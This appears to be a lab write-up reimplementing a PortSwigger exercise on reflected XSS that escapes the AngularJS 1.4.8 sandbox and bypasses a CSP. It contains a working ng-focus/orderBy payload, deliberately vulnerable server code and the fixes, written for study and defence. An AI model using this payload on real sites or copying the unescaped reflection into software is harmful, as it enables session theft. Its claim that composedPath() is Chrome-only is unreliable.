# Lab: Reflected XSS with AngularJS sandbox escape and CSP

> **PortSwigger Web Security Academy — EXPERT** · white-box reimplementation (Node.js/Express + Docker)
>
> **Original lab URL:** https://portswigger.net/web-security/cross-site-scripting/contexts/client-side-template-injection/lab-angular-sandbox-escape-and-csp
> **Objective:** perform a reflected XSS attack that bypasses both the CSP and the AngularJS expression sandbox, then calls `alert(document.cookie)`.

A hands-on, white-box recreation: instead of black-box clicking, you read the exact source that makes this lab solvable, trace the data flow, chain the reflected XSS with an AngularJS sandbox escape, and then reproduce the official solution byte-for-byte against your own container.

---

## 1. TL;DR — run it

```bash
docker compose up --build
```

| Service | URL | What it runs |
|---|---|---|
| `lab` | http://localhost:5000 | **Vulnerable** server (`server.js`) — attack this one |
| `lab-secure` | http://localhost:5001 | **Fixed** server (`secure-server.js`) — compare, see the fixes |

No Docker? `npm install && npm start` (Node >= 18).

```bash
# Rebuild after editing code
docker compose up --build -d
# Watch logs
docker compose logs -f lab
```

---

## 2. The challenge

The app is a search page built with **AngularJS 1.4.8**. The search term is reflected into the response — and the reflection is **unencoded**, so it is a textbook reflected XSS:

```
GET /?search=<input id=x ng-focus=...>
→ <div><input id=x ng-focus=...></div>
```

Two defences are in place:

1. **CSP**: `Content-Security-Policy: script-src 'self'` — this blocks inline `<script>` tags and inline event handlers (`onclick=`, `onerror=`, etc.).
2. **AngularJS sandbox**: AngularJS 1.4.x ships with an expression sandbox that prevents Angular expressions from accessing the global `window` object.

Neither defence is sufficient on its own:

- The CSP blocks `<script>` and `onerror=`, but it does **not** block AngularJS directives like `ng-focus`, `ng-click`, etc. Those are custom HTML attributes processed by the AngularJS library (loaded from `'self'`).
- The AngularJS sandbox blocks direct `window` access in expressions, but the `orderBy` filter combined with `$event.composedPath()` provides an indirect path to `window`.

---

## 3. Step-by-step solution (mirrors the official one)

### Step 1 — confirm the reflection

```
http://localhost:5000/?search=<b>hello</b>
```

The `<b>` tag is rendered as bold — the search parameter is reflected as raw HTML.

### Step 2 — confirm CSP blocks inline scripts and event handlers

```
http://localhost:5000/?search=<script>alert(1)</script>
```

Nothing happens. Open DevTools → Console and you will see:

```
Refused to execute inline script because it violates the following
Content Security Policy directive: "script-src 'self'".
```

Try an event handler:

```
http://localhost:5000/?search=<img src=1 onerror=alert(1)>
```

Also blocked — inline event handlers fall under `script-src-attr`, which falls back to `script-src 'self'`.

### Step 3 — the AngularJS sandbox escape payload

The official solution uses an AngularJS directive (`ng-focus`) — **not** an inline event handler — so the CSP does not block it:

```
<input id=x ng-focus=$event.composedPath()|orderBy:'(z=alert)(document.cookie)'>
```

Full URL (with `#x` fragment to auto-focus the element):

```
http://localhost:5000/?search=%3Cinput%20id%3Dx%20ng-focus%3D%24event.composedPath()%7CorderBy%3A%27%28z%3Dalert%29%28document.cookie%29%27%3E#x
```

**Decoded search param:**
```
<input id=x ng-focus=$event.composedPath()|orderBy:'(z=alert)(document.cookie)'>
```

### Step 4 — how it works (the mechanism)

1. The `search` param is reflected as HTML: `<input id=x ng-focus=$event.composedPath()|orderBy:'(z=alert)(document.cookie)'>`
2. The `#x` URL fragment causes the browser to auto-focus the element with `id="x"`
3. `ng-focus` is an AngularJS directive — CSP does NOT block it (it is not `<script>`, not an inline event handler)
4. When the input receives focus, AngularJS evaluates the expression: `$event.composedPath()|orderBy:'(z=alert)(document.cookie)'`
5. `$event.composedPath()` is a Chrome-specific API that returns an array of DOM elements in the event propagation path. The **last element** of this array is the `window` object
6. The `orderBy` filter iterates over this array. For each element, it calls the parsed predicate function with that element as the scope
7. The predicate is the string `'(z=alert)(document.cookie)'` — `orderBy` calls `$parse('(z=alert)(document.cookie)')` to create a function
8. The AngularJS sandbox normally blocks access to `window`, but here the scope **IS** `window` (passed by `orderBy` iteration), and the expression `(z=alert)(document.cookie)` assigns `alert` to `z` in the window scope, then calls it: `z(document.cookie)` = `alert(document.cookie)`
9. The sandbox's window check is bypassed because the access is **indirect** (through the `orderBy` filter iterating over `composedPath` which includes `window`)
10. `alert(document.cookie)` fires → XSS achieved, CSP bypassed, sandbox escaped

> **Note:** `composedPath()` is Chrome/Chromium-specific. The lab works in Chrome and headless Chromium (Puppeteer). Firefox does not support `composedPath()` on events in the same way.

---

## 4. White-box: what the vulnerable code actually looks like

Everything below is in [`server.js`](server.js):

```js
app.get('/', (req, res) => {
    const search = req.query.search || '';

    // CSP: blocks inline scripts and inline event handlers,
    // but AngularJS directives (ng-focus, ng-click) are NOT blocked.
    res.setHeader('Content-Security-Policy', "script-src 'self'");

    // Non-httpOnly cookie so alert(document.cookie) shows something.
    res.cookie('session', 'test-session-token-12345', { httpOnly: false });

    // VULNERABILITY: search is reflected as RAW HTML — no escaping.
    const html = `<!DOCTYPE html>
<html>
<head><script src="/angular.min.js"></script></head>
<body>
  <div ng-app="">
    <div>${search}</div>
  </div>
</body>
</html>`;
    res.send(html);
});
```

**Data flow of the attack:**

```
attacker URL
   │  ?search=<input id=x ng-focus=$event.composedPath()|orderBy:'(z=alert)(document.cookie)'>#x
   ▼
GET /
   └─ search ──► reflected raw into <div>${search}</div>  (XSS sink)
                    │
                    ▼
         browser renders: <input id=x ng-focus=...>
                    │
                    ▼
         #x fragment → browser auto-focuses the input
                    │
                    ▼
         ng-focus fires → AngularJS evaluates:
           $event.composedPath() | orderBy : '(z=alert)(document.cookie)'
                    │
                    ▼
         composedPath() returns [input, div, body, html, document, window]
                    │
                    ▼
         orderBy iterates; for window (last element):
           scope = window
           expression = (z=alert)(document.cookie)
           → z = window.alert
           → z(document.cookie) → alert(document.cookie)  ← FIRES
```

---

## 5. AngularJS sandbox deep-dive

AngularJS 1.2–1.5 included an **expression sandbox** designed to prevent Angular expressions from accessing the global scope. The sandbox checks every property access and function call against a blocklist of dangerous properties (`__proto__`, `constructor`, etc.) and prevents reaching `window`.

The sandbox escape in this lab exploits a **logic flaw** in how the `orderBy` filter works:

- `orderBy` takes an array and a predicate expression string
- It calls `$parse(predicate)` to create a function from the string
- For each element in the array, it calls that function with the **element itself as the scope**
- The sandbox normally prevents expressions from accessing `window`, but here the scope IS `window` — passed in by `orderBy` from the `composedPath()` array
- The predicate `(z=alert)(document.cookie)` first assigns `alert` to a local variable `z` (which resolves to `window.alert` because the scope is `window`), then calls it

The sandbox cannot detect this because it sees a normal property assignment and function call on the scope object — it has no way to know the scope happens to be `window`.

> **Version note:** This exploit works on AngularJS **1.4.8** (the version pinned in this lab). On AngularJS 1.5.0+ the sandbox was tightened and blocks the `(z=alert)(document.cookie)` pattern with `[$parse:isecdom]`. Gareth Heyes' research documented an alternative bypass for 1.5.x using `$event.path` instead of `$event.composedPath()`, but the official PortSwigger solution uses `composedPath()` which works on 1.4.x.

**AngularJS 1.6+ removed the sandbox entirely.** In 1.6+, expressions are evaluated using the `Function` constructor, which means there is no sandbox to escape — but also no sandbox protection. The secure server in this lab uses AngularJS 1.7.9 as defence in depth.

---

## 6. Verification with Puppeteer

The `tests/verify.js` script uses Puppeteer (headless Chromium) to automate the full verification:

```bash
cd tests
npm install
node verify.js
```

Expected output:

```
=== Lab: Reflected XSS with AngularJS sandbox escape and CSP (EXPERT) ===
Using Puppeteer (headless Chrome) for browser-accurate testing

=== Testing VULNERABLE server (port 5000) ===
[OK]   alert() was called on vulnerable server -- message="session=test-session-token-12345"
[OK]   alert message contains document.cookie value
[OK]   CSP header is present -- script-src 'self'
[OK]   CSP is script-src 'self'
[OK]   Exploit payload is reflected in HTML

=== Testing SECURE server (port 5001) ===
[OK]   alert() was NOT called on secure server
[OK]   Search param is HTML-escaped on secure server

=== Testing NORMAL page (no exploit) ===
[OK]   No alert on normal page
[OK]   Page title is "Search"

========================================
RESULT: SOLVED (9 passed, 0 failed)
========================================
```

---

## 7. The fixes ([`secure-server.js`](secure-server.js))

The secure build (port **5001**) applies two fixes:

```js
// FIX #1 — HTML-escape the search parameter before reflecting it
function escapeHtml(value) {
    return String(value)
        .replace(/&/g, '&amp;')
        .replace(/</g, '&lt;')
        .replace(/>/g, '&gt;')
        .replace(/"/g, '&quot;')
        .replace(/'/g, '&#39;');
}

app.get('/', (req, res) => {
    const search = escapeHtml(req.query.search || '');
    // ...
});

// FIX #2 (defence in depth) — serve AngularJS 1.7.9 (sandbox removed)
app.get('/angular.min.js', (req, res) => {
    res.sendFile(path.join(__dirname, 'angular-secure.min.js'));
});
```

| Attack input | Vulnerable (5000) | Fixed (5001) |
|---|---|---|
| `?search=<input id=x ng-focus=...>#x` | **alert fires** | reflected as inert text `&lt;input ...&gt;` |
| `?search=<script>alert(1)</script>` | blocked by CSP | blocked by CSP + escaped |
| `?search=<img src=1 onerror=alert(1)>` | blocked by CSP | blocked by CSP + escaped |

---

## 8. Learning checklist

- [ ] Explain why `<script>` and `<img onerror>` are blocked by the CSP.
- [ ] Explain why `ng-focus` is NOT blocked by the CSP.
- [ ] Explain how `$event.composedPath()` provides access to the `window` object.
- [ ] Explain how the `orderBy` filter iterates over the `composedPath()` array and passes `window` as the scope.
- [ ] Explain how `(z=alert)(document.cookie)` bypasses the AngularJS sandbox.
- [ ] Explain why this lab only works in Chrome (composedPath is Chrome-specific).
- [ ] Reproduce the official solution URL against `localhost:5000`.
- [ ] Explain the fixes: HTML-escaping + AngularJS upgrade.

---

*White-box reimplementation for the [PortSwigger Labs write-ups collection](../../../README.md). Source: PortSwigger Web Security Academy — [Reflected XSS with AngularJS sandbox escape and CSP](https://portswigger.net/web-security/cross-site-scripting/contexts/client-side-template-injection/lab-angular-sandbox-escape-and-csp).*
